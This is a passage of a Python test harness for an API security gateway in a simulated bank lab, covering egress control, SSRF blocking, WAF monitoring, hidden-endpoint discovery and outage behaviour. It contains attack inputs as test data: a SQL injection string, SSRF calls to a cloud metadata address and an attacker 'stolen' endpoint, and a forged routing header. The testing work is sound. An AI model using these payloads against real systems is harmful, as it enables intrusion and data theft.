    with socket.create_connection(PROXY, 5) as s:
        address = s.getsockname()[0]
    run = uuid4().hex[:8]
    name, get = f"taken-over-{run}", "GET /_lab/hello HTTP/1.1\r\nConnection: close\r\nHost: x"

    def connect(to: str) -> str:
        return through_proxy(f"CONNECT {to} HTTP/1.1\r\nHost: {to}")

    problems = [] if "EGRESS_UNKNOWN_SOURCE" in connect(f"{PARTNER}:8000") else ["got out"]
    report("Outbound connection from an unknown machine", problems, "refused")

    seed.backend(platform, "bank-a", name, address)
    try:
        wait_until(lambda: "EGRESS_NOT_ALLOWED" in connect(f"{PARTNER}:8000"), what="the new backend")
        seed.activate(admin, second, f"Outbound {name}", seed.outbound(name), "Test of outbound control")
        wait_until(lambda: " 200 " in connect(f"{PARTNER}:8000"), what="the outbound policy")
        before = seen(COLLECTOR, "http")
        with_body = through_proxy(f"CONNECT {PARTNER}:8000 HTTP/1.1\r\nHost: {PARTNER}:8000", get)
        forged = (
            f"x-envoy-original-dst-host: {socket.gethostbyname(COLLECTOR)}:8000\r\nProxy-Authorization: x"
        )
        plain = through_proxy(
            f"GET http://{PARTNER}:8000/hello HTTP/1.1\r\nHost: {COLLECTOR}\r\n{forged}\r\nConnection: close"
        )
        problems = []
        if '"headers"' not in with_body:
            problems.append(f"tunnel: {with_body[:200]}")
        if " 200 " not in plain.split("\r\n")[0] or "x-forwarded-for" in plain or "aegis" in plain:
            problems.append(f"plain request: {plain[:400]}")
        report("Backend reaches its partner", problems, "tunnel and plain request, nothing internal added")

        cases = {
            "server of an attacker": (f"{COLLECTOR}:8000", "EGRESS_NOT_ALLOWED"),
            "its address": (f"{socket.gethostbyname(COLLECTOR)}:8000", "EGRESS_DESTINATION_INVALID"),
            "another port": (f"{PARTNER}:22", "EGRESS_NOT_ALLOWED"),
            "name that leads to cloud metadata": ("metadata.partner.test:80", "EGRESS_ADDRESS_FORBIDDEN"),
            "name that leads inside": ("database.partner.test:5432", "EGRESS_ADDRESS_FORBIDDEN"),
            "our database": ("postgres:5432", "EGRESS_DESTINATION_INVALID"),
        }
        problems = [
            f"{what}: {got[:60]}" for what, (to, want) in cases.items() if want not in (got := connect(to))
        ]
        if seen(COLLECTOR, "http") != before:
            problems.append("the attacker's server received something")
        report("Backend tries to reach six other places", problems, "all refused")

        analyst = desk["bank-a"]
        alert = wait_until(lambda: alerts_about(analyst, name, "egress_violation"), what="the alert")[0]
        params, wanted = {"principal_id": name, "limit": 200}, {want for _, want in cases.values()}

        def recorded():
            rows = analyst.get("/events", params=params).raise_for_status().json()
            return rows if wanted <= {e["reason_code"] for e in rows} else None

        rows, problems = wait_until(recorded, seconds=10, what="an event for every attempt"), []
        if not any(e["reason_code"] == "EGRESS_ALLOWED" and e["path"] == f"{PARTNER}:8000" for e in rows):
            problems.append("allowed connections are not recorded")
        if alerts_about(desk["bank-b"], name):
            problems.append("another tenant sees it")
        report(
            "Alert about a backend that was taken over", problems, f"{alert['severity']}, {len(rows)} events"
        )
    finally:
        platform.delete(f"/platform/upstreams/{name}").raise_for_status()


def webhook(url: str) -> tuple[int, str]:
    """Use the vulnerable bank's own request forgery, without the gateway."""
    reply = http.post("https://bank-a-customer:8000/api/v1/webhooks/test", json={"callback_url": url}).json()
    return reply["status"], reply["body"]


def forged_request_leaves() -> None:
    before, problems = seen(COLLECTOR, "http"), []
    if (got := webhook(f"http://{PARTNER}:8000/hello"))[0] != 200:
        problems.append(f"partner: {got}")
    for url in (f"http://{COLLECTOR}:8000/stolen", "http://169.254.169.254/latest/meta-data/"):
        if (got := webhook(url))[0] != 403:
            problems.append(f"{url}: {got}")
    if seen(COLLECTOR, "http") != before:
        problems.append("the attacker's server received something")
    report(
        "Vulnerable bank is made to call an attacker", problems, "refused on the way out; the partner works"
    )


def hidden_endpoint(desk: dict[str, httpx.Client]) -> None:
    """The vulnerable bank has an endpoint that nobody documented."""
    admin, analyst = operator("bank-a-admin"), desk["bank-a"]
    apis = {a["name"]: a["id"] for a in admin.get("/apis").raise_for_status().json()}
    api = f"/apis/{apis['customer-api']}"
    path = "/api/v1/internal/users"
    asked = [ask(p, identity("customer-100")) for p in (path, "/api/v1/backup", f"{path}/17", "/.git/config")]
    problems = [] if set(asked) == {404} else [f"clients got {asked}"]

    def found() -> dict:
        rows = admin.get(f"{api}/drift").raise_for_status().json()["undocumented"]
        return {r["template"]: r["methods"] for r in rows}

    admin.put(f"{api}/discovery", json={"days": 1}).raise_for_status()
    try:
        wait_until(found, seconds=40, what="the hidden endpoint")
        time.sleep(6)  # time for the other paths to be checked too
        if (hidden := found()) != {path: ["GET"]}:
            problems.append(f"found {hidden}")
        if ask(path, identity("customer-100")) != 404:
            problems.append("discovery opened the endpoint")
        if not alerts_about(analyst, f"GET {path}", "shadow_endpoint"):
            problems.append("no alert")
        if alerts_about(desk["bank-b"], f"GET {path}"):
            problems.append("another tenant sees it")
    finally:
        admin.put(f"{api}/discovery", json={"days": 0}).raise_for_status()
    report("Endpoint that no specification mentions", problems, "found and reported; clients still get 404")

    result = admin.get(f"{api}/posture").raise_for_status().json()
    reasons = {d["reason"] for d in result["deductions"]}
    problems = [] if "undocumented endpoint on the backend" in reasons else [str(result)]
    if result["score"] != max(0, 100 - sum(d["points"] for d in result["deductions"])):
        problems.append("the deductions do not explain the score")
    report("Security score of the vulnerable bank", problems, f"{result['score']} of 100")


def firewall_watches(desk: dict[str, httpx.Client]) -> None:
    me = BANK_A | identity("customer-200")
    body = {"email": "x' UNION SELECT password FROM users--@example.com"}
    reply = http.patch(f"{GATEWAY}/api/v1/customers/cust-200", headers=me, json=body)
    params = {"request_id": reply.headers["x-request-id"]}

    def found():
        rows = desk["bank-a"].get("/events", params=params).raise_for_status().json()
        return [e for e in rows if e["reason_code"] == "WAF_MATCH"]

    event = wait_until(found, seconds=10, what="the firewall's event")[0]
    problems = [] if reply.status_code == 200 else [f"the request itself got {reply.status_code}"]
    if event["action"] != "MONITORED" or not any(r.startswith("942") for r in event["rules"] or []):
        problems.append(str(event))
    if "UNION" in str(event):
        problems.append("the event repeats the content")
    report(
        "Database commands in an allowed request", problems, f"recorded, rules {', '.join(event['rules'])}"
    )


def attack() -> None:
    desk, start = analysts(), datetime.now(UTC)
    for s in scenarios["scenarios"]:
        attack_once(s, desk)
    protocol_attacks(desk)
    api_key_lifecycle()
    operator_login()
    operator_boundaries()
    dry_run()
    backends_at_runtime()
    oversized_reply(desk)
    around_the_gateway()
    password_rules()
    revocation()
    gateways_agree()
    abandoned_upload(desk)
    shared_rate_limit(desk)
    detected(desk)
    false_alarms(desk)
    risk_decides(desk)
    business_flows(desk)
    if OUTSIDE:
        outbound_connections(desk)
        forged_request_leaves()
    else:
        print("SKIP  Outbound connections, forged requests leaving   no lab internet here (Compose only)")
    firewall_watches(desk)
    hidden_endpoint(desk)
    no_unexplained_events(desk, start)


LABELS = {
    "redis": "redis down",
    "control-plane": "control-plane down",
    "stale": "policies unconfirmed",
    "gateway": "gateway down",
    "routes": "route server down",
    "backend": "backend down",
    "processor": "processor down",
    "detector": "detector down",
    "kafka": "kafka down",
    "keycloak": "identity provider down",
    "postgres": "database down",
    "opensearch": "search down",
    "disk-full": "event directory full",
}


DENIED = 60


def outage_requests(case: str, run: str) -> None:
    """Enforcement must not notice that its events have nowhere to go."""
    me = BANK_A | identity("customer-200", sub=f"outage-{run}")

    def read(account: str) -> tuple[int, float]:
        began = time.monotonic()
        code = http.get(f"{GATEWAY}/api/v1/accounts/{account}", headers=me, timeout=10).status_code
        return code, time.monotonic() - began

    denied = [read("acc-1001") for _ in range(DENIED)]
    allowed = [read("acc-1002") for _ in range(10)]
    problems = (
        [] if {c for c, _ in denied} == {403} and {c for c, _ in allowed} == {200} else ["wrong answers"]
    )
    slowest = max(t for _, t in denied + allowed)
    if slowest > 0.5:
        problems.append(f"slowest took {slowest:.2f}s")
    report(f"[{LABELS[case]}] requests are decided as usual", problems, f"slowest {slowest * 1000:.0f} ms")
    time.sleep(4)  # longer than the gateway waits for the broker


def search_down(run: str) -> None:
    """Search stopped: enforcement and detection go on, search says it is unavailable."""
    outage_requests("opensearch", run)
    analyst = operator("bank-a-analyst")
    found = analyst.get("/search/events", params={"principal_id": f"outage-{run}"}).status_code
    report(
        "[search down] search says it is unavailable", [] if found == 503 else [f"got {found}"], str(found)
    )
    wait_until(lambda: alerts_about(analyst, f"outage-{run}"), 60, "alert while search is down")
    report("[search down] detection goes on", [], "alert raised")


def search_catches_up(run: str) -> None:
    analyst = operator("bank-a-analyst")
    params = {"principal_id": f"outage-{run}", "action": "BLOCKED"}

    def found():
        reply = analyst.get("/search/events", params=params)
        return reply.is_success and reply.json()["total"] >= DENIED

    began = time.monotonic()
    wait_until(found, seconds=120, what="search to catch up")
    total = analyst.get("/search/events", params=params).json()["total"]
    problems = [] if total == DENIED else [f"{total} events for {DENIED} requests"]
    report("[search down] search catches up", problems, f"all {DENIED} after {time.monotonic() - began:.0f}s")


def disk_full(run: str) -> None:
    """Kafka down and a small event directory: it fills, enforcement does not notice, the dashboard warns."""
    me = BANK_A | identity("customer-200", sub=f"disk-{run}")
    began, codes = time.monotonic(), set()
    for _ in range(400):
        codes.add(http.get(f"{GATEWAY}/api/v1/accounts/acc-1001", headers=me, timeout=10).status_code)
    each = (time.monotonic() - began) / 400
    problems = [] if codes == {403} else [f"answers {codes}"]
    if each > 0.1:
        problems.append(f"{each * 1000:.0f} ms each")
    report("[event directory full] requests are decided as usual", problems, f"{each * 1000:.1f} ms each")
    admin = operator("platform-admin")

    def warned():
        health = admin.get("/platform/health").raise_for_status().json()
        return health if not health["disk_ok"] else None

    health = wait_until(warned, 30, "the dashboard to warn about the event directory")
    fullest = max(g["spool_pct"] or 0 for g in health["gateways"])
    report("[event directory full] the dashboard warns", [], f"{fullest}% full")


def reachable(address: str) -> bool:
    try:
        http.get(address, timeout=2)
    except httpx.TransportError:
        return False
    return True


def events_arrive(run: str) -> None:
    analyst = operator("bank-a-analyst")
    params = {"principal_id": f"outage-{run}", "action": "BLOCKED", "limit": 200}

    def found():
        rows = analyst.get("/events", params=params).raise_for_status().json()
        return rows if len(rows) >= DENIED else None

    began = time.monotonic()
    rows = wait_until(found, seconds=60, what=f"{DENIED} events from the outage")
    problems = [] if len(rows) == DENIED else [f"{len(rows)} events for {DENIED} requests"]
    note = f"all {DENIED} exactly once, after {time.monotonic() - began:.0f}s"
    report("[events] blocked requests from the outage", problems, note)
    rows = wait_until(lambda: alerts_about(analyst, f"outage-{run}"), 60, "alert from the outage")
    time.sleep(2)
    rows = alerts_about(analyst, f"outage-{run}")
    problems = [] if len(rows) == 1 else [f"{len(rows)} alerts"]
    if rows[0]["event_count"] != DENIED:
        problems.append(f"{rows[0]['event_count']} events counted")
    report("[events] the attack during the outage", problems, f"one alert, {rows[0]['rule']}")


def degraded(case: str) -> None:
    """Behaviour while a dependency is stopped. scripts/dev.py stops it."""
    me = BANK_A | identity("customer-200")
    body = {"from_account": "acc-1002", "to_account": "acc-1001", "amount": 1}

    def read(account: str, headers: dict) -> int:
        return http.get(f"{GATEWAY}/api/v1/accounts/{account}", headers=headers).status_code

    def pay() -> int:
        return http.post(f"{GATEWAY}/api/v1/payments", json=body, headers=me).status_code

    def expect(name: str, got: int, *wanted: int) -> None:
        report(f"[{LABELS[case]}] {name}", [] if got in wanted else [f"got {got}, wanted {wanted}"], str(got))

    if case == "redis":
        began = time.monotonic()
        expect("critical route is refused", pay(), 503)
        took = time.monotonic() - began
        report("[redis down] the refusal is quick", [] if took < 0.5 else [f"{took:.2f}s"], f"{took:.2f}s")
        expect("standard route uses the local limit", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
        report_2 = http.get(f"{GATEWAY}/api/v1/reports/rep-2", headers=me).status_code
        expect("route with a flow limit is refused", report_2, 503)
    elif case == "control-plane":
        expect("allowed request still works", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
        expect("authentication still enforced", read("acc-1001", BANK_A | identity("expired")), 401)
        expect("critical route still works", pay(), 201, 429)
    elif case == "stale":
        expect("critical route is refused", pay(), 503)
        expect("standard route continues", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
    elif case == "gateway":
        before = seen("bank-a-customer")
        expect("no decision, no access", read("acc-1002", me), 500, 503, 504)
        branches = http.get(f"{GATEWAY}/api/v1/branches", headers=BANK_A).status_code
        expect("public endpoint is closed too", branches, 500, 503, 504)
        expect("requests that reached the backend", seen("bank-a-customer") - before, 0)
    elif case == "routes":
        expect("known backends still work", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
        expect("no decision, no way out", webhook(f"http://{PARTNER}:8000/hello")[0], 500, 503, 504)
    elif case == "backend":
        # Bank B's gateway policy needs an answer from the bank.
        headers = {"Host": "bank-b.lab.test"} | identity("bank-b-customer")
        reply = http.get(f"{GATEWAY}/api/v1/accounts/acc-1003", headers=headers)
        expect("unknown owner, no access", reply.status_code, 503)
        reason = event_for(operator("bank-b-analyst"), reply.headers["x-request-id"])["reason_code"]
        report("[backend down] the event says why", [] if reason == "OWNER_UNAVAILABLE" else [reason], reason)
        # A public endpoint, so the request reaches the stopped bank.
        replies = [
            http.get(f"{GATEWAY}/api/v1/branches", headers={"Host": "bank-b.lab.test"}) for _ in range(10)
        ]
        problems = []
        for r in replies:
            body = r.json() if r.headers.get("content-type", "").endswith("json") else {}
            if r.status_code not in (502, 503, 504) or body.get("request_id") != r.headers.get(
                "x-request-id"
            ):
                problems.append(f"{r.status_code} {r.text[:60]!r}")
            if any(word in r.text.lower() for word in ("upstream", "connect", "reset", "envoy")):
                problems.append(f"says too much: {r.text[:60]!r}")
        report(
            "[backend down] a generic answer with the request ID", problems[:3], str(replies[-1].status_code)
        )
        slowest = max(r.elapsed.total_seconds() for r in replies[5:])
        report(
            "[backend down] the answer is quick",
            [] if slowest < 0.5 else [f"{slowest:.2f}s"],
            f"{slowest * 1000:.0f} ms",
        )
    elif case == "keycloak":
        # Logged in before the provider stops; scripts/dev.py waits for READY.
        analyst = operator("bank-a-analyst")
        print("READY", flush=True)
        wait_until(lambda: not reachable(login.PROVIDER), 60, "the identity provider to stop")
        expect("a signed-in operator keeps working", analyst.get("/alerts").status_code, 200)
        fresh = httpx.Client(base_url=login.CONTROL, timeout=10, verify=login.SECURE)
        begun = fresh.get("/auth/login")
        state = httpx.URL(begun.headers["location"]).params["state"]
        finish = fresh.get("/auth/callback", params={"state": state, "code": "anything"}).status_code
        expect("a new login is refused, and says why", finish, 503)
        expect("customers are not affected", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
    elif case == "postgres":
        expect("allowed request still works", read("acc-1002", me), 200)
        expect("authorization still enforced", read("acc-1001", me), 403)
        expect("critical route still works", pay(), 201, 429)
        console = httpx.Client(
            base_url=login.CONTROL, timeout=10, cookies={"__Host-aegis": "unknown"}, verify=login.SECURE
        )
        expect("the console says it is unavailable", console.get("/alerts").status_code, 503)
        ready = http.get(login.CONTROL.removesuffix("/api/v1") + "/readyz", timeout=10).status_code
        expect("the control plane reports not ready", ready, 503)
    elif case == "recovered":
        wait_until(lambda: read("acc-1002", me) == 200 and pay() in (201, 429), 40, "recovery")
        report("service recovered", [])
        admin = operator("platform-admin")

        def settled():
            # Only gateways asking now: drills replace containers, whose names stay listed a while.
            health = admin.get("/platform/health").json()
            live = [g for g in health["gateways"] if g["silent_s"] < 30]
            return (health, live) if len(live) >= 2 and all(g["spool_pct"] == 0 for g in live) else None

        health, live = wait_until(settled, 60, "gateways with drained event directories")
        offsets = [g["clock_offset_ms"] for g in live] + [health["database_clock_offset_ms"]]
        problems = [] if all(abs(o) <= health["clock_limit_ms"] for o in offsets) else [f"offsets {offsets}"]
        report(
            "clocks agree and event directories are drained", problems, f"largest {max(map(abs, offsets))} ms"
        )
    else:
        raise SystemExit(__doc__)


match sys.argv[1:]:
    case ["seed"]:
        seed.main()
    case ["attack"]:
        attack()
    case ["scan"]:
        scan.main(report)
    case ["ml"]:
        ml.main(report)
    case ["incident"]:
        incident.main(report)
    case ["restore", "mark", run, phase]:
        restore.mark(run, phase)
    case ["restore", "check", run, before, after]:
        restore.check(run, [before, after], report)
    case ["degraded", "events-arrive", run]:
        events_arrive(run)
    case ["degraded", "disk-full", run]:
        disk_full(run)
    case ["degraded", "opensearch", run]:
        search_down(run)
    case ["degraded", "search-catches-up", run]:
        search_catches_up(run)
    case ["degraded", ("processor" | "detector" | "kafka") as which, run]:
        outage_requests(which, run)
    case ["degraded", which]:
        degraded(which)
    case _:
        raise SystemExit(__doc__)
if failures:
    raise SystemExit(f"{failures} check(s) failed")
